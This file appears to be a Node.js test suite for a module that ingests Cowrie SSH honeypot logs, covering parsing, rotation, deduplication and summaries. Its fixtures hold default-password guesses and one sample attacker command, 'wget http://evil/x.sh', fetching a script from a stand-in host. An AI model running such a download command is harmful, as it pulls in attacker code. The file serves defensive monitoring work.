import assert from "node:assert/strict";
import { mkdtemp, rm, writeFile, appendFile } from "node:fs/promises";
import os from "node:os";
import path from "node:path";
import { test } from "node:test";

const dir = await mkdtemp(path.join(os.tmpdir(), "honeypot-test-"));
process.env.HONEYPOT_LOG_DIR = dir;
process.env.HONEYPOT_DATABASE_FILE = path.join(dir, "db", "honeypot.sqlite");
const { parseCowrieLine, isCowrieLogName, ingestHoneypotLogs, readHoneypotSessions, closeHoneypotDatabase } = await import("../server/honeypotLogs.js");

const line = (data) => JSON.stringify({ src_ip: "203.0.113.9", session: "s1", timestamp: "2026-12-21T10:00:00.000000Z", ...data });
const recent = (offsetMs, data) => line({ timestamp: new Date(Date.now() - offsetMs).toISOString(), ...data });

test("parseCowrieLine keeps credentials, commands and ignores other events", () => {
  const login = parseCowrieLine(line({ eventid: "cowrie.login.failed", username: "root", password: "123456" }));
  assert.equal(login.kind, "login");
  assert.equal(login.username, "root");
  assert.equal(login.password, "123456");
  assert.equal(login.success, 0);
  assert.equal(parseCowrieLine(line({ eventid: "cowrie.login.success", username: "root", password: "x" })).success, 1);
  assert.equal(parseCowrieLine(line({ eventid: "cowrie.command.input", input: "uname -a" })).text, "uname -a");
  assert.equal(parseCowrieLine(line({ eventid: "cowrie.session.closed", duration: "12.5" })).duration, 12.5);
  assert.equal(parseCowrieLine(line({ eventid: "cowrie.log.open" })), null);
  assert.equal(parseCowrieLine("not json"), null);
  assert.equal(parseCowrieLine(line({ eventid: "cowrie.command.input", input: "x", timestamp: "bad" })), null);
});

test("isCowrieLogName accepts numbered and dated rotations but not compressed or other files", () => {
  for (const name of ["cowrie.json", "cowrie.json.1", "cowrie.json.2026-12-21"]) assert.equal(isCowrieLogName(name), true, name);
  for (const name of ["cowrie.json.gz", "cowrie.json.2026-12-21.gz", "cowrie.log", "xcowrie.json"]) assert.equal(isCowrieLogName(name), false, name);
});

test("parseCowrieLine strips control characters and truncates long input", () => {
  const row = parseCowrieLine(line({ eventid: "cowrie.command.input", input: `a\u0000b${"x".repeat(1000)}` }));
  assert.equal(row.text.includes("\u0000"), false);
  assert.equal(row.text.length, 300);
});

test("ingest is incremental, deduplicated and survives truncation; summary aggregates", async () => {
  const file = path.join(dir, "cowrie.json");
  await writeFile(file, [
    recent(5000, { eventid: "cowrie.session.connect", protocol: "ssh" }),
    recent(4000, { eventid: "cowrie.client.version", version: "SSH-2.0-libssh" }),
    recent(3000, { eventid: "cowrie.login.failed", username: "root", password: "admin" }),
    recent(2000, { eventid: "cowrie.login.success", username: "root", password: "toor" }),
    recent(1000, { eventid: "cowrie.command.input", input: "wget http://evil/x.sh" }),
    ""
  ].join("\n"));
  assert.equal((await ingestHoneypotLogs()).inserted, 5);
  assert.equal((await ingestHoneypotLogs()).inserted, 0);

  await appendFile(file, `${recent(500, { eventid: "cowrie.session.closed", duration: "4.5" })}\n{"half":`);
  assert.equal((await ingestHoneypotLogs()).inserted, 1);

  const summary = await readHoneypotSessions({ days: 1 });
  assert.equal(summary.enabled, true);
  assert.equal(summary.totals.sessions, 1);
  assert.equal(summary.totals.logins, 2);
  assert.equal(summary.totals.successes, 1);
  assert.equal(summary.totals.commands, 1);
  assert.deepEqual(summary.topPasswords.map((item) => item.value).sort(), ["admin", "toor"]);
  assert.equal(summary.topCommands[0].value, "wget http://evil/x.sh");
  assert.equal(summary.sessions[0].loggedIn, true);
  assert.equal(summary.sessions[0].duration, 4.5);
  assert.equal(summary.sessions[0].client, "SSH-2.0-libssh");

  // Rotation with copytruncate: the file is shorter than the saved offset, new content is read from the start.
  await writeFile(file, `${recent(100, { session: "s2", eventid: "cowrie.login.failed", username: "pi", password: "raspberry" })}\n`);
  assert.equal((await ingestHoneypotLogs()).inserted, 1);
  assert.equal((await readHoneypotSessions({ days: 1 })).totals.sessions, 2);
});

test("the export returns every session with all logins and commands, the page view stays capped", async () => {
  const file = path.join(dir, "cowrie.json");
  const lines = [];
  for (let i = 0; i < 250; i += 1) {
    lines.push(recent(60_000 + i * 10, { session: `bulk${i}`, src_ip: `198.51.100.${i % 250}`, eventid: "cowrie.login.failed", username: "u", password: `p${i}` }));
  }
  // One session with more commands and logins than the page view keeps (25 and 10).
  for (let i = 0; i < 30; i += 1) {
    lines.push(recent(30_000 - i, { session: "chatty", eventid: "cowrie.command.input", input: `cmd${i}` }));
    lines.push(recent(30_000 - i, { session: "chatty", eventid: "cowrie.login.failed", username: "u", password: `c${i}` }));
  }
  await appendFile(file, `${lines.join("\n")}\n`);
  await ingestHoneypotLogs();

  const page = await readHoneypotSessions({ days: 1, limit: 500 });
  assert.equal(page.sessions.length, 200);
  const chattyPage = page.sessions.find((item) => item.id === "chatty");
  assert.equal(chattyPage.commands.length, 25);

  const full = await readHoneypotSessions({ days: 1, full: true });
  assert.ok(full.sessions.length > 250);
  assert.equal(full.sessions.length, full.totals.sessions);
  const chatty = full.sessions.find((item) => item.id === "chatty");
  assert.equal(chatty.commands.length, 30);
  assert.equal(chatty.credentials.length, 30);
});

test("readHoneypotSessions reports disabled when no folder is set", async () => {
  const { config } = await import("../server/config.js");
  const saved = config.honeypotLogDir;
  config.honeypotLogDir = "";
  try {
    assert.deepEqual(await readHoneypotSessions(), { enabled: false });
  } finally {
    config.honeypotLogDir = saved;
  }
});

test("cleanup", async () => {
  closeHoneypotDatabase();
  await rm(dir, { recursive: true, force: true });
});
